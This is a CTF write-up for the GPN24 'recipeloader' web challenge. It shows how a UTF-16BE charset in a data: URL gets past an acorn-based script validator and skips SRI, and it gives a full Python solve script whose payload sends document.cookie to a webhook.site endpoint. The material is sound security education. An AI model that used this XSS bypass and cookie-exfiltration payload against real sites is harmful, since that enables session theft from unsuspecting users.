# recipeloader

- Category: Web
- Difficulty: Medium
- Event: GPN CTF / GPN24
- Files Provided: `recipeloader.zip` (gzip tar containing `index.html` and `admin.js`)
- Tools Used: python3, tar, curl, base64, a headless Chromium for local validation, webhook.site for exfil

## Overview

The description is "You can load a javascript recipe pls no(w) xss," which is the kind of taunt that tells you exactly what the box wants and nothing about how it's defended. The app loads a JavaScript "recipe" from a URL you supply, but it does not just trust it. It fetches the URL, parses the text with acorn, and refuses to inject it unless the file is exactly one statement: `recipe = <some string literal>`. Only then does it create a `<script src=url>` and append it. For most protocols it pins an SRI hash so the bytes can't change between the check and the load.

The flag was a cookie sat on `localhost:1337` inside an admin bot's browser. To read it I needed real script execution on that origin, and the validator was built specifically to stop that. The way through was a charset differential in how a `data:` URL gets decoded: `fetch().text()` reads one thing, `<script src>` runs another, and because `data:` is treated as a static protocol nobody ever reconciles the two. The flag is redacted here.

## Initial Recon

The handout claims to be a zip. It is actually a gzip tar, which I only mention because I checked before trusting it.

```bash
file attachments/recipeloader.zip
tar xzf attachments/recipeloader.zip   # index.html + admin.js
```

Two files, and they tell the whole story.

`index.html` is served on `localhost:1337`. Its flow:

1. Read `?url=` from the query string.
2. `txt = await fetch(url).then(r => r.text())`.
3. `isRecipeAssignmentProgram(txt)`: acorn-parse the text and assert it is **exactly one** ExpressionStatement of the form `recipe = <string literal | no-substitution template literal>`. Anything else fails.
4. Make a `<script>`, set `s.src = url`.
5. `isScriptStatic(url)` decides SRI:
   - static protocols `{data, blob, javascript, mailto, resource, ssh, tel}` -> **no** integrity attribute.
   - `{http, https, ws, ...}` -> `s.integrity = "sha256-" + base64(sha256(txt))`.
   - unknown protocol -> throws.
6. Append the script to the DOM.

`admin.js` is an Express bot on `:8080`. The public host proxies `/bot*` to 8080 and everything else to the app on 1337. The relevant route:

- `GET /bot/run?url=` requires `url` to start with `http://localhost:1337`.
- The bot navigates to `http://localhost:1337`, runs `document.cookie = "flag" + process.env.FLAG`, then navigates to my URL and sleeps ten seconds.

So the flag is a cookie on `localhost:1337` with a default path and no HttpOnly, which means `document.cookie` can read it. I need code execution on that origin and a way to send the value somewhere I can see it. The ten-second sleep is my window.

## Key Insight

The SRI path is genuinely solid. For an `http:` recipe the app fetches the body, hashes it, and pins that hash to the `<script>`. I tried the obvious TOCTOU (serve `recipe = "a"` to the `fetch`, serve evil to the `<script>` load) and Chromium blocked it. The server got hit twice and the swapped second response failed the integrity check. That door is shut.

The interesting line is `isScriptStatic`. A `data:` URL is "static," so it skips SRI entirely. The reasoning is that a `data:` URL carries its own bytes and can't change between the fetch and the load, so why bother hashing it. That assumption is wrong, and not because the bytes change. The bytes are identical both times. What changes is how they're *decoded*.

- `fetch("data:application/javascript;charset=utf-16be,<bytes>").then(r => r.text())` in Chromium decodes the body as UTF-8 and silently ignores the `charset` parameter.
- `<script src="data:application/javascript;charset=utf-16be,<bytes>">` honors the charset and decodes the same body as big-endian UTF-16.

UTF-8 and UTF-16BE readings of the same bytes are completely different programs. The validator inspects the UTF-8 reading. The browser executes the UTF-16BE reading. Nothing compares them, because `data:` skipped SRI. That is the bug, and it is exactly the "url parsing is hard even for browsers" the flag is laughing about.

One more thing I needed: acorn tolerates NUL and other control bytes inside a string or template literal. The UTF-8 view of my crafted bytes is going to be full of garbage codepoints, and acorn has to swallow them without complaint. It does. It only cares about the shape `recipe = \`...\``, not what's inside the backticks.

## Exploitation Plan

1. Pick a byte stream whose UTF-8 decode is a single valid `recipe = \`...\`` template literal (acorn passes), and whose UTF-16BE decode is attacker JavaScript.
2. Deal with the alignment: the bytes that form `recipe=\`` in UTF-8 also form four UTF-16BE codepoints (junk CJK characters). Neutralize them so they don't break my JS.
3. Make the payload read `document.cookie` and ship it to a webhook.
4. Encode the whole thing as a `data:application/javascript;charset=utf-16be,...` URL.
5. Nest it in the app's `?url=` and submit that to `/bot/run` so the admin bot runs it on `localhost:1337`.
6. Read the cookie out of the webhook.

## Walkthrough

### Laying out the bytes

I need one byte stream that reads two ways:

- UTF-8: `recipe=` + `` ` `` + (anything, including NULs) + `` ` `` — a single template-literal assignment. acorn must accept it and `isScriptStatic` must call it static.
- UTF-16BE: valid JS that reads and exfils the cookie.

Split the stream into a header and a body:

```
[ recipe=`  ]  [  utf16be("=0;" + EVIL + "//")  ]  [  `  ]
   8 bytes              N bytes                       1 byte
```

The header `recipe=\`` is exactly 8 bytes, which is also 4 UTF-16BE codepoints. Those 4 codepoints decode to CJK junk. If I just let them sit at the start of my JS program they'd be a syntax error, so I prefix the payload with `=0;`. In sloppy mode that turns the junk into `<junk> = 0;`, a throwaway assignment that swallows the garbage and moves on. Crude, but it parses.

The body is `utf16be_encode("=0;" + EVIL + "//")`:

- UTF-16BE reading: `=0; <cookie exfil> //`.
- UTF-8 reading: a wall of NUL-laden bytes that acorn happily treats as the interior of the template literal opened by the header backtick and closed by the trailing backtick.

The trailing `//` in the UTF-16BE reading comments out the dangling closing backtick (which exists only to satisfy the UTF-8 view), so the JS view ends cleanly.

### Building the payload

```python
# build16b.py
from urllib.parse import quote

WEBHOOK = "https://webhook.site/<bucket>"

evil_js = (
    f"fetch('{WEBHOOK}/c?ck='+encodeURIComponent(document.cookie),"
    f"{{mode:'no-cors'}});"
    f"new Image().src='{WEBHOOK}/i?ck='+encodeURIComponent(document.cookie)"
)

header  = b"recipe=\x60"                          # "recipe=`"  -> 8 bytes / 4 utf16be chars
inner   = ("=0;" + evil_js + "//").encode("utf-16-be")
trailer = b"\x60"                                 # closing backtick for the UTF-8 view

raw = header + inner + trailer
```

I sent two redundant exfil channels (`fetch` no-cors and an `Image().src`) because I had ten seconds and no patience for a single request quietly failing.

Sanity-check the UTF-8 view parses as the validator expects, by running the same acorn check the app does:

```python
import subprocess, json
utf8_text = raw.decode("utf-8", errors="replace")
# node -e 'require("acorn").parse(text,{ecmaVersion:2020})'  must not throw,
# and must be exactly one  recipe = <template literal>  ExpressionStatement.
```

I validated the full thing against a local copy of the app and a faithful re-implementation of the bot in a real headless Chromium before touching the live instance. UTF-8 view: validator passes. UTF-16BE view: cookie leaves the page.

### Assembling the URLs

```python
data_url  = "data:application/javascript;charset=utf-16be," + quote(raw, safe="")
inner_url = "http://localhost:1337/?url=" + quote(data_url, safe="")
bot_url   = f"https://<instance>.gpn24.ctf.kitctf.de/bot/run?url=" + quote(inner_url, safe="")
```

The `/bot/run` guard only checks that `url` starts with `http://localhost:1337`, and it does — the `data:` URL is hidden inside that origin's own `?url=` parameter.

### Firing it

```bash
curl "https://<instance>.gpn24.ctf.kitctf.de/bot/run?url=\
http%3A%2F%2Flocalhost%3A1337%2F%3Furl%3D\
data%3Aapplication%2Fjavascript%3Bcharset%3Dutf-16be%2C<encoded raw>"
```

The bot set its flag cookie, navigated to my nested `data:` URL on `localhost:1337`, the page fetched it (UTF-8, validator green), injected it as a static script with no SRI, and Chromium ran the UTF-16BE decode. Within seconds the webhook bucket had a hit.

## Solve Script

```python
#!/usr/bin/env python3
# exploit.py — recipeloader (GPN24)
# Build the utf-16be data: recipe, nest it in the app's ?url=, fire it at /bot/run.
from urllib.parse import quote

INSTANCE = "https://<instance>.gpn24.ctf.kitctf.de"
WEBHOOK  = "https://webhook.site/<bucket>"

def build_recipe():
    evil = (
        f"fetch('{WEBHOOK}/c?ck='+encodeURIComponent(document.cookie),"
        f"{{mode:'no-cors'}});"
        f"new Image().src='{WEBHOOK}/i?ck='+encodeURIComponent(document.cookie)"
    )
    header  = b"recipe=\x60"                       # 8 bytes == 4 utf16be codepoints
    inner   = ("=0;" + evil + "//").encode("utf-16-be")
    trailer = b"\x60"
    raw = header + inner + trailer
    # UTF-8 view: recipe=`<garbage>`  (acorn: one recipe=template-literal stmt -> PASS, data: -> no SRI)
    # UTF-16BE view: <junk>=0; <cookie exfil> //
    return "data:application/javascript;charset=utf-16be," + quote(raw, safe="")

def main():
    data_url  = build_recipe()
    inner_url = "http://localhost:1337/?url=" + quote(data_url, safe="")
    bot_url   = INSTANCE + "/bot/run?url=" + quote(inner_url, safe="")
    print("Submit this to the bot:")
    print(bot_url)
    print("\nThen poll the webhook bucket. The cookie arrives as:  flag" + "GPNCTF{...}")
    print("Strip the leading 'flag' (from `document.cookie = \"flag\"+FLAG`) to get the flag.")

if __name__ == "__main__":
    main()
```

Operationally: spawn the instance, point `INSTANCE`/`WEBHOOK` at the live host and a fresh bucket, run the script, submit the printed URL, and poll the bucket's API. The instance is dynamic, so on expiry I re-spawned and re-ran with a new webhook.

## Flag Path

The webhook callback arrived as the raw cookie value:

```text
flagGPNCTF{...}        # value redacted
```

The leading `flag` is the bot's own doing — it sets `document.cookie = "flag" + process.env.FLAG`, so the cookie name and value run together into one string. Strip the `flag` prefix and what remains is the flag, whose value plainly admits that URL parsing is hard even for browsers.

Confirmed solved. Flag value omitted here: `[flag omitted]`.

## Lessons Learned

"This protocol is static, so its bytes can't change" is not the same as "this URL decodes the same way everywhere." SRI defends against the bytes changing. It does nothing about two different decoders reading the same bytes as two different programs, and skipping it on `data:` for "can't change" reasons is the whole hole. When a validator and an executor look at the same input through different lenses — here a UTF-8 parser versus a UTF-16BE script loader — the gap between the lenses is the attack surface.

## Alternatives and Dead Ends

All of these were tested in a real headless Chromium, not assumed.

- **acorn vs V8 parser differential.** I spent real time hunting for a parse where acorn would see one statement and V8 would run something else: HTML comments `<!-- -->`, hashbang `#!`, BOM, line continuations, fancy template literals, sequence/binary RHS. acorn and V8 agree on statement boundaries every time. No bypass of the single-`recipe=` check this way.
- **SRI TOCTOU on http.** Server returns `recipe = "a"` to the `fetch`, evil to the `<script>` load. SRI is computed from the fetch text and blocks the swap. Confirmed: the server is hit twice and the evil response is rejected.
- **Malformed-integrity fail-open.** `Uint8Array.toBase64()` produces standard base64, which is a valid integrity value, so there's no malformed-hash path that disables checking.
- **data: fetch vs script with identical bytes.** Plain, `;base64`, percent-encoding, embedded whitespace and newlines, `#fragment`, `%00` — all decode identically in both paths. The charset case is the only divergence.
- **javascript: and blob: as `<script src>`.** Don't execute (onerror). `fetch("javascript:")` throws. Remote `data://`/blob also onerror.
- **UTF-7 and unsupported charsets.** Chromium falls back to UTF-8 for both `fetch` and `<script>`, so there's no divergence. The differential only exists for a charset Chromium honors in `<script>` but ignores in `fetch`. `utf-16be` is that sweet spot.
- **URL protocol confusion** to make `new URL()` report a static protocol while `<script src>` loads `http:` — none found.

A note that mattered: the bot has internet egress. webhook.site received the callback within seconds, which is the only reason exfil-to-an-external-endpoint was viable at all.
